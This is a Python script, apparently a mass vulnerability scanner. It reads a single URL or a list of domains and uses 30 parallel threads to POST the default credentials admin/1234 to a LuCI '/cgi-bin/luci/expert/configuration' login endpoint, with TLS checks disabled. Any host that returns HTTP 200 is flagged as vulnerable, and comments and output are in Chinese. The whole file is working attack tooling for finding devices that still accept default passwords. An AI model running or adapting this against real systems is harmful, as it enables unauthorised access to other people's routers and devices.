import argparse
import textwrap
from enum import verify
from multiprocessing.dummy import Pool
import requests,warnings
import urllib3
urllib3.disable_warnings()
def main():
    banner=r"""
    .================================================================.
    ||                           SCANNER                            ||
    ||             Exp： Python3 Scanner.py -h                      ||
    |'--------------------------------------------------------------'|
    ||                           HEELO,WORLD                        ||
    |'=============================================================='|
    """
    print(banner)
    parser=argparse.ArgumentParser(formatter_class=argparse.RawDescriptionHelpFormatter,epilog=textwrap.dedent('使用说明:将漏洞验证内容编写至POCS.py文件'))
    parser.add_argument("-u",dest="url",type=str,help="URL")
    parser.add_argument("-f",dest="file",type=str,help="FILE")
    args=parser.parse_args()
    urls=[]
    if args.url:
        if 'http' in args.url:
            urls.append(args.url)
        else:
            urls.append(f"http://{args.url}")
    elif args.file:
        try:
            with open(args.file,'r+')as f:
                for domain in f:
                    domain=domain.strip()
                    if 'http' in domain:
                        urls.append(domain)
                    else:
                        urls.append(f"http://{domain}")
        except Exception as e:
            print(e)
    pool=Pool(30)
    pool.map(check,urls)
def check(domain):
    url=f"{domain}/cgi-bin/luci/expert/configuration"
    headers={
        'User-Agent': 'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/127.0.0.0 Safari/537.36',
        'Content-Type':'application/x-www-form-urlencoded'
    }
    data='language_choice=en&username=admin&password=1234&time_choice=GMT-0'
    try:
        response=requests.post(url=url,headers=headers,data=data,verify=False,timeout=3,allow_redirects=False)
        print(url)
        if(response.status_code==200):
            print(f"[+]{domain}存在漏洞")
            print(f"响应码:{response.status_code}")
        else:
            print(f"[-]{domain}不存在漏洞")
            print(f"响应码:{response.status_code}")
    except Exception as e:
        print(e)
if __name__=='__main__':
    main()
